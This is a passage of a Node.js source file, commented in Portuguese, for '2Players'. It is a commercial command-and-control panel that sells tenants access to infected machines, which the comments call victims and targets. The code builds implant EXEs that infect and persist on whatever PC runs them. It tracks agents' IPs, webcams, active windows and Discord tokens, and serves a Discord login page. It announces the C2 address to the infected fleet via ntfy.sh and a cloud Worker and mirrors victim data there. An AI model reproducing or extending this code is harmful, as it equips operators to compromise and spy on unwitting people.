        error: 'sem URL publica: suba o tunel (INICIAR.bat) e o painel publica sozinho',
      });
    }
    // Um EXE gerado com localhost se auto-infecta na maquina que o executa.
    // Aconteceu no host de desenvolvimento (rodada 29): o binario apontava
    // para 127.0.0.1:8787 e, executado localmente, virou agente e se
    // persistiu. Aqui o build recusa URL de loopback e exige um endereco
    // que so o alvo alcance (IP da LAN, 10.0.2.2 no NAT do VirtualBox, ou
    // o tunel). O painel continua escutando em 127.0.0.1.
    const hostDoBuild = (() => {
      try {
        return new URL(serverUrl).hostname.toLowerCase();
      } catch {
        return '';
      }
    })();
    const loopback =
      hostDoBuild === 'localhost' ||
      hostDoBuild === '::1' ||
      /^127\./.test(hostDoBuild) ||
      hostDoBuild === '0.0.0.0';
    if (loopback) {
      return json_response(res, 400, {
        ok: false,
        error:
          'URL de loopback recusada: um EXE apontando para ' + hostDoBuild +
          ' se auto-infecta na maquina que o executar. Use o IP da LAN, ' +
          '10.0.2.2 numa VM com NAT, ou o tunel.',
        public_url: serverUrl,
      });
    }
    const built = build_tenant_exe(tenant, serverUrl);
    if (!built.ok) return json_response(res, 400, built);
    audit(req, tenant.id, req.view.user_id, 'build', `exe gerado para ${tenant.name}`);
    const name = String(tenant.name || 'cliente').replace(/[^A-Za-z0-9_-]+/g, '_').slice(0, 40);
    binary_response(res, 200, built.buffer, 'application/octet-stream', `${name}.exe`);
  });
}

function handle_admin_page(req, res) {
  if (CONFIG.require_desktop && !request_hwid(req)) {
    return text_response(res, 403, 'Use o painel 2PLAYERS.exe');
  }
  // portatil extrai tudo lado a lado; a pasta usa public/. Sem o fallback o
  // /admin do artefato respondia "admin.html ausente".
  const candidatos = [path.join(HERE, 'public', 'admin.html'), path.join(HERE, 'admin.html')];
  const alvo = candidatos.find((caminho) => fs.existsSync(caminho)) || candidatos[0];
  return fsp
    .readFile(alvo, 'utf8')
    .then((html) => text_response(res, 200, html, 'text/html; charset=utf-8'))
    .catch(() => text_response(res, 404, 'admin.html ausente'));
}

function tenant_public(row) {
  return {
    id: row.id,
    name: row.name,
    plan: row.plan,
    active: Boolean(row.active),
    expires_at: row.expires_at ? iso(row.expires_at) : '',
    expires_ms: row.expires_at || 0,
    max_agents: row.max_agents,
    agents: db.prepare('SELECT COUNT(*) AS n FROM agents WHERE tenant_id = ?').get(row.id).n,
    users: sql.user_by_tenant.all(row.id).map((u) => ({
      id: u.id, username: u.username, role: u.role,
      last_login: u.last_login ? iso(u.last_login) : '',
      hwid: u.hwid || '',
    })),
    token: atrest_dec(row.token),
    tls_pin: row.tls_pin || '',
    c2_cert_fp: row.c2_cert_fp || '',
    c2_cert_revoked: Boolean(row.c2_cert_revoked),
    created_at: iso(row.created_at),
  };
}

function handle_admin_tenants(req, res) {
  json_response(res, 200, {
    tenants: sql.tenant_all.all().map(tenant_public),
    invites: sql.invite_all.all().map((row) => ({
      code: row.code, tenant_id: row.tenant_id, uses: row.uses, max_uses: row.max_uses,
      expires_at: row.expires_at ? iso(row.expires_at) : '',
      created_at: iso(row.created_at), note: row.note || '',
    })),
  });
}

// Remove um tenant sem deixar residuo. Nao ha FK/cascade no schema: agentes,
// comandos, implantes, usuarios, sessoes, agendas, convites, eventos e auditoria
// ficavam orfaos. Roda numa transacao; lapides ficam para barrar sync/heartbeat.
function delete_tenant_rows(tenantId) {
  const agent_ids = db.prepare('SELECT id FROM agents WHERE tenant_id = ?').all(tenantId)
    .map((row) => String(row.id));
  const now = Date.now();
  const marks = agent_ids.map(() => '?').join(',');
  const contagem = { agents: 0, commands: 0, implants: 0, users: 0, sessions: 0, schedules: 0, audit: 0 };
  db.exec('BEGIN IMMEDIATE');
  try {
    for (const id of agent_ids) {
      sql.tombstone_add.run(id, now, 'tenant_removido', tenantId);
    }
    if (agent_ids.length) {
      for (const tabela of ['commands', 'frames', 'tpm_identities', 'opens', 'ip_history', 'discord_tokens', 'events']) {
        const removidas = db.prepare(`DELETE FROM ${tabela} WHERE agent_id IN (${marks})`).run(...agent_ids);
        if (tabela === 'commands') contagem.commands = removidas.changes;
      }
    }
    contagem.agents = db.prepare('DELETE FROM agents WHERE tenant_id = ?').run(tenantId).changes;
    contagem.implants = db.prepare('DELETE FROM implants WHERE tenant_id = ?').run(tenantId).changes;
    db.prepare('DELETE FROM invites WHERE tenant_id = ?').run(tenantId);
    contagem.schedules = db.prepare('DELETE FROM schedules WHERE tenant_id = ?').run(tenantId).changes;
    contagem.sessions = db.prepare('DELETE FROM auth_sessions WHERE tenant_id = ?').run(tenantId).changes;
    contagem.users = db.prepare('DELETE FROM users WHERE tenant_id = ?').run(tenantId).changes;
    contagem.audit = db.prepare('DELETE FROM audit WHERE tenant_id = ?').run(tenantId).changes;
    db.prepare('DELETE FROM tenants WHERE id = ?').run(tenantId);
    db.exec('COMMIT');
    return contagem;
  } catch (error) {
    try { db.exec('ROLLBACK'); } catch { /* ignora */ }
    throw error;
  }
}

function handle_admin_tenant(req, res) {
  return read_json(req).then((body) => {
    const action = String(body.action || 'create');
    if (action === 'create') {
      const name = String(body.name || '').trim();
      if (name.length < 2) return json_response(res, 400, { ok: false, error: 'nome curto' });
      const id = 't_' + crypto.randomBytes(6).toString('hex');
      const token = crypto.randomBytes(32).toString('hex');
      const days = Math.max(1, Math.min(3650, Number(body.days) || 30));
      const expires = Date.now() + days * 86400000;
      sql.tenant_add.run(id, name, atrest_lookup(token), String(body.plan || 'mensal'), expires,
                         Number(body.max_agents) || 100, Date.now(), String(body.notes || ''));
      audit(req, id, req.view.user_id, 'tenant_criado', name);
      return json_response(res, 200, { ok: true, id, token, expires_at: iso(expires) });
    }
    const id = String(body.tenant || '');
    const row = sql.tenant_get.get(id);
    if (!row) return json_response(res, 404, { ok: false, error: 'tenant desconhecido' });
    if (action === 'update') {
      const pinBody = body.tls_pin === undefined ? null : String(body.tls_pin || '').trim().toLowerCase();
      if (pinBody && !/^[0-9a-f]{64}$/.test(pinBody)) {
        return json_response(res, 400, { ok: false, error: 'tls_pin invalido (64 hex)' });
      }
      const expires = body.days ? Date.now() + Math.max(1, Number(body.days)) * 86400000 : row.expires_at;
      sql.tenant_update.run(
        String(body.name || row.name), String(body.plan || row.plan), expires,
        Number(body.max_agents || row.max_agents), body.active === false ? 0 : 1, id
      );
      if (pinBody !== null) sql.tenant_pin.run(pinBody, id);
      // Desativar/vencer um tenant derruba as sessoes vivas dele na hora.
      if (!tenant_active(sql.tenant_get.get(id))) sql.session_tenant.run(id);
      audit(req, id, req.view.user_id, 'tenant_editado', '');
      return json_response(res, 200, { ok: true });
    }
    if (action === 'rotate') {
      const token = crypto.randomBytes(32).toString('hex');
      sql.tenant_token.run(atrest_lookup(token), id);
      audit(req, id, req.view.user_id, 'token_rotacionado', '');
      return json_response(res, 200, { ok: true, token });
    }
    if (action === 'revoke_cert') {
      sql.tenant_c2_revoke.run(id);
      audit(req, id, req.view.user_id, 'mtls_revogado', '');
      return json_response(res, 200, { ok: true, revoked: true });
    }
    if (action === 'rotate_cert') {
      try {
        fs.rmSync(path.join(CONFIG.data_dir, 'c2-clients', `${id}.pfx`), { force: true });
      } catch { /* ignora */ }
      sql.tenant_c2_clear.run(id);
      audit(req, id, req.view.user_id, 'mtls_rotacionado', '');
      return json_response(res, 200, { ok: true });
    }
    if (action === 'delete') {
      let limpeza = null;
      try {
        limpeza = delete_tenant_rows(id);
      } catch (error) {
        return json_response(res, 500, { ok: false, error: 'falha ao remover tenant: ' +
          String((error && error.message) || error).slice(0, 140) });
      }
      try {
        fs.rmSync(path.join(CONFIG.data_dir, 'c2-clients', `${id}.pfx`), { force: true });
      } catch { /* ignora */ }
      // Auditoria da remocao fica fora do escopo do tenant (tenant_id NULL).
      audit(req, null, req.view.user_id, 'tenant_removido', `${id} ${JSON.stringify(limpeza)}`);
      mirror_agents('tenant_removido');
      return json_response(res, 200, { ok: true, cleanup: limpeza });
    }
    return json_response(res, 400, { ok: false, error: 'acao desconhecida' });
  });
}

// Criacao atomica do dono: um assinante + um login (um unico HWID).
// O login so existe nesse assinante; para outro cliente, crie outro login.
function handle_admin_login(req, res) {
  return read_json(req).then((body) => {
    const name = String(body.name || body.username || '').trim();
    const username = String(body.username || '').trim();
    const password = String(body.password || '');
    const rawHwid = String(body.hwid || '').trim();
    const hwid = rawHwid ? normalize_hwid(rawHwid) : '';
    if (name.length < 2) return json_response(res, 400, { ok: false, error: 'nome do cliente curto' });
    if (username.length < 3) return json_response(res, 400, { ok: false, error: 'login curto' });
    if (password.length < 10) return json_response(res, 400, { ok: false, error: 'senha precisa de 10+ caracteres' });
    if (rawHwid && !hwid) return json_response(res, 400, { ok: false, error: 'hwid invalido (64 hex)' });
    if (sql.user_by_name.get(username)) return json_response(res, 409, { ok: false, error: 'login ja existe' });
    if (hwid && sql.user_by_hwid.get(hwid)) return json_response(res, 409, { ok: false, error: 'hwid ja liberado para outro login' });
    const days = Math.max(1, Math.min(3650, Number(body.days) || 30));
    const expires = Date.now() + days * 86400000;
    const maxAgents = Math.max(1, Math.min(10000, Number(body.max_agents) || 100));
    const tenantId = 't_' + crypto.randomBytes(6).toString('hex');
    const userId = 'u_' + crypto.randomBytes(6).toString('hex');
    const token = crypto.randomBytes(32).toString('hex');
    const salt = make_salt();
    const now = Date.now();
    try {
      db.exec('BEGIN IMMEDIATE');
      sql.tenant_add.run(tenantId, name, atrest_lookup(token), 'mensal', expires, maxAgents, now,
        String(body.notes || 'criado pelo painel do dono'));
      sql.user_add.run(userId, tenantId, username, hash_password(password, salt), salt, null, 'tenant', now,
        hwid || null);
      db.exec('COMMIT');
    } catch (error) {
      try { db.exec('ROLLBACK'); } catch { /* ignora */ }
      const msg = String(error && error.message ? error.message : error);
      return json_response(res, 409, { ok: false, error: 'nao foi possivel criar o login: ' + msg.slice(0, 140) });
    }
    audit(req, tenantId, req.view.user_id, 'login_criado', username);
    return json_response(res, 200, {
      ok: true,
      tenant: { id: tenantId, name, expires_at: iso(expires) },
      user: { id: userId, username, hwid },
    });
  });
}

function handle_admin_user(req, res) {
  return read_json(req).then((body) => {
    const action = String(body.action || 'create');
    if (action === 'create') {
      const requestedRole = String(body.role || 'tenant').toLowerCase();
      const isRoot = requestedRole === 'root';
      const tenantId = isRoot ? 'master' : String(body.tenant || '');
      const username = String(body.username || '').trim();
      const password = String(body.password || '');
      if (!isRoot && !sql.tenant_get.get(tenantId)) return json_response(res, 404, { ok: false, error: 'tenant desconhecido' });
      // Um assinante = um login = um conjunto de vitimas. Para outro cliente,
      // crie outro assinante; isso impede que dois logins vejam os mesmos alvos.
      if (!isRoot) {
        const already = db.prepare('SELECT COUNT(*) AS n FROM users WHERE tenant_id = ?').get(tenantId).n;
        if (Number(already) > 0) {
          return json_response(res, 409, {
            ok: false,
            error: 'este assinante ja tem login; crie um assinante novo para outro cliente',
          });
        }
      }
      if (username.length < 3) return json_response(res, 400, { ok: false, error: 'usuario curto' });
      if (password.length < 10) return json_response(res, 400, { ok: false, error: 'senha precisa de 10+ caracteres' });
      if (sql.user_by_name.get(username)) return json_response(res, 409, { ok: false, error: 'usuario ja existe' });
      const raw_hwid = String(body.hwid || '').trim();
      const hwid = raw_hwid ? normalize_hwid(raw_hwid) : '';
      if (raw_hwid && !hwid) return json_response(res, 400, { ok: false, error: 'hwid invalido (64 hex)' });
      if (hwid && sql.user_by_hwid.get(hwid)) return json_response(res, 409, { ok: false, error: 'hwid ja liberado para outro cliente' });
      const salt = make_salt();
      const id = 'u_' + crypto.randomBytes(6).toString('hex');
      const papel = isRoot ? 'root' : (requestedRole === 'viewer' ? 'viewer' : 'tenant');
      sql.user_add.run(id, tenantId, username, hash_password(password, salt), salt, null, papel, Date.now(), hwid || null);
      audit(req, isRoot ? null : tenantId, req.view.user_id, isRoot ? 'root_criado' : 'usuario_criado', username);
      return json_response(res, 200, { ok: true, id, role: papel, tenant: tenantId });
    }
    const id = String(body.user || '');
    const user = sql.user_get.get(id);
    if (!user) return json_response(res, 404, { ok: false, error: 'usuario desconhecido' });
    if (action === 'password') {
      const password = String(body.password || '');
      if (password.length < 10) return json_response(res, 400, { ok: false, error: 'senha curta' });
      const salt = make_salt();
      sql.user_password.run(hash_password(password, salt), salt, id);
      sql.session_user.run(id);
      audit(req, user.tenant_id, req.view.user_id, 'senha_trocada', user.username);
      return json_response(res, 200, { ok: true });
    }
    if (action === 'totp' || action === 'recovery') {
      if (action === 'totp' && body.disable) {
        sql.user_totp.run(null, id);
        sql.user_recovery.run(null, id);
        return json_response(res, 200, { ok: true, disabled: true });
      }
      if (action === 'recovery' && !user.totp_secret) {
        return json_response(res, 400, { ok: false, error: 'ative o 2FA antes' });
      }
      if (action === 'totp') {
        const secret = totp_secret_new();
        sql.user_totp.run(atrest_enc(secret), id);
      }
      const codes = recovery_codes_new(8);
      sql.user_recovery.run(atrest_enc(JSON.stringify(codes.hashes)), id);
      if (action === 'recovery') {
        return json_response(res, 200, { ok: true, recovery_codes: codes.display });
      }
      const secret = atrest_dec(sql.user_get.get(id).totp_secret);
      return json_response(res, 200, {
        ok: true,
        secret,
        uri: `otpauth://totp/2Players:${encodeURIComponent(user.username)}?secret=${secret}&issuer=2Players`,
        code_now: totp_at(secret, Math.floor(Date.now() / 30000)),
        recovery_codes: codes.display,
      });
    }
    if (action === 'hwid') {
      const raw_hwid = String(body.hwid || '').trim();
      const hwid = raw_hwid ? normalize_hwid(raw_hwid) : '';
      if (raw_hwid && !hwid) return json_response(res, 400, { ok: false, error: 'hwid invalido (64 hex)' });
      if (hwid) {
        const other = sql.user_by_hwid.get(hwid);
        if (other && other.id !== id) return json_response(res, 409, { ok: false, error: 'hwid ja liberado para outro cliente' });
      }
      sql.user_hwid.run(hwid || null, id);
      sql.session_user.run(id);
      audit(req, user.tenant_id, req.view.user_id, 'hwid_alterado', hwid ? 'hwid liberado' : 'hwid removido');
      return json_response(res, 200, { ok: true, hwid });
    }
    if (action === 'disable') {
      sql.user_disable.run(body.disabled ? 1 : 0, id);
      sql.session_user.run(id);
      return json_response(res, 200, { ok: true });
    }
    if (action === 'delete') {
      sql.user_delete.run(id);
      sql.session_user.run(id);
      return json_response(res, 200, { ok: true });
    }
    return json_response(res, 400, { ok: false, error: 'acao desconhecida' });
  });
}

function handle_stream(req, res) {
  res.writeHead(200, {
    'Content-Type': 'text/event-stream; charset=utf-8',
    'Cache-Control': 'no-cache, no-transform',
    Connection: 'keep-alive',
    'X-Accel-Buffering': 'no',
  });
  res.write(': 2players stream\n\n');
  let n = 0;
  const timer = setInterval(() => {
    n += 1;
    try {
      res.write(`event: tick\ndata: ${n}\n\n`);
    } catch {
      clearInterval(timer);
    }
  }, 2000);
  req.on('close', () => clearInterval(timer));
  req.on('error', () => clearInterval(timer));
}

function handle_me(req, res) {
  const view = req.view;
  const tenant = view.tenant_id ? sql.tenant_get.get(view.tenant_id) : null;
  json_response(res, 200, {
    ok: true,
    role: view.role,
    username: view.username,
    tenant: view.tenant_id || 'root',
    tenant_name: tenant ? tenant.name : 'root',
    expires_at: tenant && tenant.expires_at ? iso(tenant.expires_at) : '',
    max_agents: tenant ? tenant.max_agents : null,
    agents: scoped_agents(view).length,
    has_base: fs.existsSync(base_exe_path()),
  });
}

function handle_backup_download(req, res) {
  const file = snapshot_db('manual');
  let buffer = fs.readFileSync(file);
  if (file.endsWith('.enc')) buffer = atrest_decifrar_backup(buffer);
  const nome = path.basename(file).replace(/\.enc$/, '.db');
  binary_response(res, 200, buffer, 'application/octet-stream', nome);
}

// ---------------------------------------------------------------- portatil

const runtime_pack = {
  path: first_non_empty(process.env.NEXUS_PACK, ''),
  last_signature: '',
};

function db_signature() {
  if (VAULT) return vault.assinatura(CONFIG.data_dir);
  try {
    const stat = fs.statSync(DB_PATH);
    return `${stat.size}:${Math.round(stat.mtimeMs)}`;
  } catch {
    return '';
  }
}

function repack(force = false) {
  if (!runtime_pack.path) return false;
  const signature = db_signature();
  if (!force && signature === runtime_pack.last_signature) return false;
  try {
    build_portable(runtime_pack.path, {
      data_dir: CONFIG.data_dir,
      token: CONFIG.token,
      port: String(CONFIG.port),
    });
    runtime_pack.last_signature = signature;
    log_event('pacote', null, `PAINEL.bat atualizado (${signature})`);
    return true;
  } catch (error) {
    log_event('pacote_erro', null, String(error.message || error));
    return false;
  }
}

// ---------------------------------------------------------------- nuvem
// Espelho de estado no Worker. Todo painel que subir em qualquer PC puxa daqui
// e ve a lista inteira, mesmo que nunca tenha rodado o exe.

const SYNC = {
  url: first_non_empty(process.env.NEXUS_SYNC_URL).replace(/\/+$/, ''),
  token: first_non_empty(process.env.NEXUS_SYNC_TOKEN, CONFIG.token),
  state: 'local',
  last_push: 0,
  last_pull: 0,
  last_signature: '',
  last_error: '',
};

// Se ninguem passou NEXUS_SYNC_URL, aceita um data/sync_url.txt. Assim da para
// ligar a nuvem depois, sem reempacotar nada.
if (!SYNC.url) {
  for (const candidate of [path.join(CONFIG.data_dir, 'sync_url.txt'),
                           path.join(HERE, 'sync_url.txt')]) {
    try {
      const text = fs.readFileSync(candidate, 'utf8').trim();
      if (/^https:\/\//.test(text)) {
        SYNC.url = text.replace(/\/+$/, '');
        break;
      }
    } catch {
      /* sem arquivo */
    }
  }
}

function sync_endpoint(path) {
  return `${SYNC.url}${path}?token=${encodeURIComponent(SYNC.token)}`;
}

async function sync_pull() {
  if (!SYNC.url) {
    SYNC.state = 'local';
    return { imported_agents: 0, imported_opens: 0 };
  }
  try {
    const response = await fetch(sync_endpoint('/sync/pull'), {
      signal: AbortSignal.timeout(20_000),
    });
    if (!response.ok) throw new Error(`http ${response.status}`);
    const data = await response.json();

    let imported_agents = 0;
    let imported_opens = 0;
    let imported_tombstones = 0;

    // lapides primeiro: alvo apagado em um PC continua apagado em todos
    for (const remote of data.tombstones || []) {
      const id = String(remote.id || remote.agent_id || '');
      if (!id) continue;
      if (!sql.tombstone_get.get(id)) {
        sql.tombstone_add.run(id, Number(remote.deleted_at) || Date.now(), remote.reason || 'sync',
                              remote.tenant_id || null);
        sql.agent_delete.run(id);
        ++imported_tombstones;
      }
    }

    for (const remote of data.agents || []) {
      const id = String(remote.id || '');
      if (!id) continue;
      if (sql.tombstone_get.get(id)) continue;
      const local = sql.agent_get.get(id);
      if (!local) {
        // 16 placeholders: id + 13 campos de texto + first_seen + last_seen
        sql.agent_touch.run(
          id, remote.name || '', remote.computer || '', remote.user || '', remote.ip || '',
          remote.public_ip || null, remote.country || '', remote.flag || '', remote.os || '',
          remote.cam || '', remote.ver || '', remote.active_window || '',
          remote.install_date || '', remote.status_json || '{}',
          Number(remote.first_seen) || Date.now(), Number(remote.last_seen) || Date.now()
        );
        ++imported_agents;
      } else if (Number(remote.last_seen) > Number(local.last_seen)) {
        sql.agent_touch.run(
          id, remote.name || '', remote.computer || '', remote.user || '', remote.ip || '',
          remote.public_ip || null, remote.country || '', remote.flag || '', remote.os || '',
          remote.cam || '', remote.ver || '', remote.active_window || '',
          remote.install_date || '', remote.status_json || '{}',
          Number(remote.first_seen) || Number(local.first_seen), Number(remote.last_seen)
        );
        ++imported_agents;
      }
    }

    for (const remote of data.opens || []) {
      const agent_id = String(remote.agent_id || '');
      if (!agent_id) continue;
      const before = sql.open_seen.get(agent_id, remote.install_date || '');
      if (!before) {
        sql.open_add.run(agent_id, remote.install_date || '', remote.public_ip || null,
                         remote.country || null, Number(remote.seen_at) || Date.now());
        ++imported_opens;
      }
    }

    for (const remote of data.opens || []) {
      const agent_id = String(remote.agent_id || '');
      if (!agent_id) continue;
      if (sql.tombstone_get.get(agent_id)) continue;
      const before = sql.open_seen.get(agent_id, remote.install_date || '');
      if (!before) {
        sql.open_add.run(agent_id, remote.install_date || '', remote.public_ip || null,
                         remote.country || null, Number(remote.seen_at) || Date.now());
        ++imported_opens;
      }
    }

    for (const remote of data.ip_history || []) {
      if (remote && remote.agent_id && remote.ip) {
        sql.ip_add.run(String(remote.agent_id), String(remote.ip), remote.country || null,
                       Number(remote.seen_at) || Date.now());
      }
    }

    SYNC.state = 'ok';
    SYNC.last_pull = Date.now();
    SYNC.last_error = '';
    if (imported_agents || imported_opens || imported_tombstones) {
      log_event('nuvem', null,
        `recebido ${imported_agents} maquina(s), ${imported_opens} abertura(s), ${imported_tombstones} lapide(s)`);
    }
    return { imported_agents, imported_opens };
  } catch (error) {
    SYNC.state = 'off';
    SYNC.last_error = String(error.message || error);
    return { imported_agents: 0, imported_opens: 0 };
  }
}

async function sync_push(force = false) {
  if (!SYNC.url) {
    SYNC.state = 'local';
    return false;
  }
  const signature = db_signature();
  if (!force && signature === SYNC.last_signature) return false;
  try {
    const agents = sql.agents_export.all();
    const opens = sql.opens_export.all();
    const tombstone_payload = sql.tombstone_all.all();
    const response = await fetch(sync_endpoint('/sync/push'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ agents, opens, tombstones: tombstone_payload, ip_history: sql.ip_export.all() }),
      signal: AbortSignal.timeout(25_000),
    });
    if (!response.ok) throw new Error(`http ${response.status}`);
    SYNC.state = 'ok';
    SYNC.last_push = Date.now();
    SYNC.last_signature = signature;
    SYNC.last_error = '';
    return true;
  } catch (error) {
    SYNC.state = 'off';
    SYNC.last_error = String(error.message || error);
    return false;
  }
}

// ---------------------------------------------------------------- backup

function snapshot_db(reason) {
  const now = new Date();
  // milissegundos no nome: dois boots no mesmo segundo nunca se sobrescrevem
  const stamp = now.toISOString().replace(/[:.]/g, '-').slice(0, 23);
  const target = path.join(BACKUP_DIR, `nexus-${stamp}-${reason}.db`);
  try {
    db.exec(`VACUUM INTO '${target.replace(/'/g, "''")}'`);
  } catch {
    fs.copyFileSync(DB_PATH, target);
  }
  const cifrado = target + '.enc';
  try {
    atrest_enc_arquivo(target, cifrado);
    fs.unlinkSync(target);
  } catch {
    return target;  // se a cifra falhar, mantem o .db
  }
  const files = fs
    .readdirSync(BACKUP_DIR)
    .filter((name) => name.endsWith('.enc'))
    .map((name) => ({ name, mtime: fs.statSync(path.join(BACKUP_DIR, name)).mtimeMs }))
    .sort((a, b) => b.mtime - a.mtime);
  for (const stale of files.slice(CONFIG.backup_keep)) {
    try {
      fs.unlinkSync(path.join(BACKUP_DIR, stale.name));
    } catch {
      /* ignora */
    }
  }
  return cifrado;
}

// ---------------------------------------------------------------- rendezvous

async function publish_rendezvous(url) {
  if (!url || !/^https:\/\//.test(url)) return false;
  const seq = (Number(meta_get('rendezvous_seq', '0')) || 0) + 1;
  meta_set('rendezvous_seq', String(seq));
  let published = false;

  // canal 1: ntfy publico (SO se o operador configurou um topico). O corpo e a
  // URL crua para o agente antigo continuar entendendo. Forjar aqui nao
  // sequestra nada: o agente so adota a URL depois do handshake autenticado
  // (/api/agent/handshake).
  if (CONFIG.topic) {
    try {
      const response = await fetch(`https://ntfy.sh/${encodeURIComponent(CONFIG.topic)}`, {
        method: 'POST',
        headers: { Title: '2Players', Priority: 'default', Tags: 'computer' },
        body: url,
        signal: AbortSignal.timeout(12_000),
      });
      runtime.last_publish = Date.now();
      if (response.ok) published = true;
      else log_event('rendezvous_erro', null, `ntfy http ${response.status}`);
    } catch (error) {
      log_event('rendezvous_erro', null, `ntfy ${(error && error.message) || error}`);
    }
  }

 // canal 2: Worker. Descoberta independente pais que bloqueia ntfy ainda
  // acha o painel pelo Worker, e vice-versa.
  if (SYNC.url) {
    try {
      const response = await fetch(sync_endpoint('/rendezvous'), {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url, seq, at: Date.now() }),
        signal: AbortSignal.timeout(12_000),
      });
      if (response.ok) published = true;
      else log_event('rendezvous_erro', null, `worker http ${response.status}`);
    } catch (error) {
      log_event('rendezvous_erro', null, `worker ${(error && error.message) || error}`);
    }
  }

  // canal 3: arquivo local, com numero de sequencia. Serve de semente para
  // qualquer painel novo que suba na mesma pasta.
  try {
    await fsp.writeFile(
      path.join(CONFIG.data_dir, 'rendezvous.json'),
      JSON.stringify({ url, seq, at: Date.now() }, null, 2),
      'utf8'
    );
  } catch {
    /* sem permissao de escrita */
  }

  if (published) {
    runtime.published_url = url;
    meta_set('public_url', url);
    log_event('rendezvous', null, `publicado ${url} (seq ${seq})`);
  } else {
    log_event('rendezvous_erro', null, `nenhum canal aceitou ${url} (seq ${seq})`);
  }
  return published;
}

async function rendezvous_tick() {
  // O arquivo data/public_url.txt e a fonte da verdade: o script do tunel
  // reescreve nele a cada volta enquanto o cloudflared esta vivo.
  // Arquivo parado = tunel morto. Publicar uma URL morta manda a frota
 // inteira para um endereco que nao responde e alvo que sai nao volta.
  let candidate = '';
  let fresh = false;
  try {
    const stat = await fsp.stat(PUBLIC_URL_FILE);
    candidate = (await fsp.readFile(PUBLIC_URL_FILE, 'utf8')).trim();
    fresh = Date.now() - stat.mtimeMs < CONFIG.rendezvous_fresh_ms;
  } catch {
    candidate = '';
  }
  if (!candidate) {
    candidate = runtime.public_url || meta_get('public_url', '');
    // URL veio da API (nao do arquivo): vale por 10 min como "viva"
    fresh = Boolean(candidate) &&
      Date.now() - runtime.last_public_url_change < 10 * 60 * 1000;
  }
  if (!candidate) return;

  if (candidate !== runtime.public_url) {
    runtime.public_url = candidate;
    runtime.last_public_url_change = Date.now();
  }
  // Sem topico configurado e sem Worker nao existe canal publico de descoberta:
  // a URL continua sendo conhecida (o painel mostra e o /x usa), mas nada e
  // anunciado em servico de terceiro.
  if (!CONFIG.topic && !SYNC.url) return;
  if (!fresh) {
    if (runtime.published_url) {
      log_event('rendezvous_pausado', null,
        'tunel sem sinal no public_url.txt: nao republica URL morta');
      runtime.published_url = '';
    }
    return;
  }
  const stale = Date.now() - runtime.last_publish > 5 * 60 * 1000;
  if (candidate !== runtime.published_url || stale) {
    await publish_rendezvous(candidate);
  }
}

// ---------------------------------------------------------------- html

async function handle_root(req, res, url) {
  if (CONFIG.require_desktop && !request_hwid(req)) {
    return text_response(res, 403, 'Use o painel 2PLAYERS.exe');
  }
  if (!token_ok(req, url)) {
    return text_response(res, 200, login_page(url.searchParams.get('erro') || '', request_hwid(req)), 'text/html; charset=utf-8');
  }
  // layout normal: public/index.html. layout portatil: tudo lado a lado.
  let html = '';
  const candidates = [UI_PATH, path.join(HERE, 'index.html')];
  for (const candidate of candidates) {
    try {
      html = await fsp.readFile(candidate, 'utf8');
      break;
    } catch {
      /* tenta o proximo */
    }
  }
  if (!html) {
    html = fallback_page(candidates);
  }
  text_response(res, 200, html, 'text/html; charset=utf-8');
}

// Pagina do Login Discord: mesma pasta public/, funciona no layout normal e no
// portatil (onde os arquivos ficam lado a lado).
async function handle_discord_page(req, res) {
  const candidates = [
    path.join(HERE, 'public', 'discord.html'),
    path.join(HERE, 'discord.html'),
  ];
  for (const candidate of candidates) {
    try {
      const html = await fsp.readFile(candidate, 'utf8');
      return text_response(res, 200, html, 'text/html; charset=utf-8');
    } catch {
      /* tenta o proximo */
    }
  }
  return text_response(res, 404, 'discord.html nao encontrado nesta instalacao');
}

function fallback_page(candidates = []) {
  const list = candidates.map((candidate) => `<li>${candidate}</li>`).join('');
  return `<!doctype html><html lang="pt-BR"><head><meta charset="utf-8"><title>2Players</title>
<style>body{background:#0d0f13;color:#e8ebf0;font:14px system-ui;padding:48px;line-height:1.6}
code{background:#1b1f27;padding:2px 6px;border-radius:4px;color:#9bc2ff}
h1{letter-spacing:.3em;font-size:18px}li{color:#8a93a3;font-size:12px}</style></head>
<body><h1>2Players</h1>
<p>O servidor subiu e autenticou, mas nao achou a interface.</p>
<p>Procurei em:</p><ul>${list}</ul>
<p>Rode <code>pack.mjs</code> de novo ou copie <code>public/index.html</code> para um desses caminhos.</p>
</body></html>`;
}

function login_page(erro = '', hwid = '') {
  const messages = {
    '1': 'Usuario ou senha incorretos.',
    '2fa': 'Codigo 2FA incorreto ou vencido.',
    'rate': 'Muitas tentativas. Espere alguns minutos.',
    'vencido': 'Sua assinatura esta vencida. Fale com o dono.',
    'hwid': 'Este PC nao esta liberado para esta conta. Envie o HWID ao dono.',
  };
  const hwidSeguro = /^[0-9a-f]{64}$/.test(hwid) ? hwid : '';
  const message = messages[String(erro)] || '';
  const warning = message
    ? '<p class="warn">' + message + '</p>'
    : '';
  return `<!doctype html><html lang="pt-BR"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>2Players</title>
<link rel="icon" href="/logo.png">
<style>
:root{color-scheme:dark}
*{box-sizing:border-box}
body{
  margin:0;min-height:100vh;display:grid;place-items:center;color:#eaf0f8;
  font:14px system-ui,"Segoe UI",Inter,Roboto,sans-serif;
  background:
    radial-gradient(900px 520px at 10% -10%, rgba(59,130,246,.22), transparent 62%),
    radial-gradient(760px 480px at 90% 6%, rgba(37,99,235,.16), transparent 60%),
    #070a10;
}
body::before{
  content:"";position:fixed;inset:0;pointer-events:none;
  background-image:linear-gradient(rgba(255,255,255,.022) 1px,transparent 1px),
                   linear-gradient(90deg,rgba(255,255,255,.022) 1px,transparent 1px);
  background-size:56px 56px;
  mask-image:radial-gradient(circle at 50% 40%,#000,transparent 75%);
}
form{
  position:relative;width:min(390px,92vw);padding:30px;border-radius:20px;
  background:linear-gradient(165deg,rgba(255,255,255,.075),rgba(255,255,255,.03));
  border:1px solid rgba(255,255,255,.10);backdrop-filter:blur(24px) saturate(150%);
  box-shadow:0 30px 70px rgba(0,0,0,.55), inset 0 1px 0 rgba(255,255,255,.10);
}
.brand{display:flex;align-items:center;gap:11px;margin-bottom:22px}
.mark{
  width:34px;height:34px;border-radius:10px;display:grid;place-items:center;flex:none;
  background:linear-gradient(145deg,#60a5fa,#3b82f6 55%,#1d4ed8);
  box-shadow:0 8px 24px rgba(59,130,246,.45), inset 0 1px 0 rgba(255,255,255,.35);
  font-weight:800;font-size:13px;color:#fff;
}
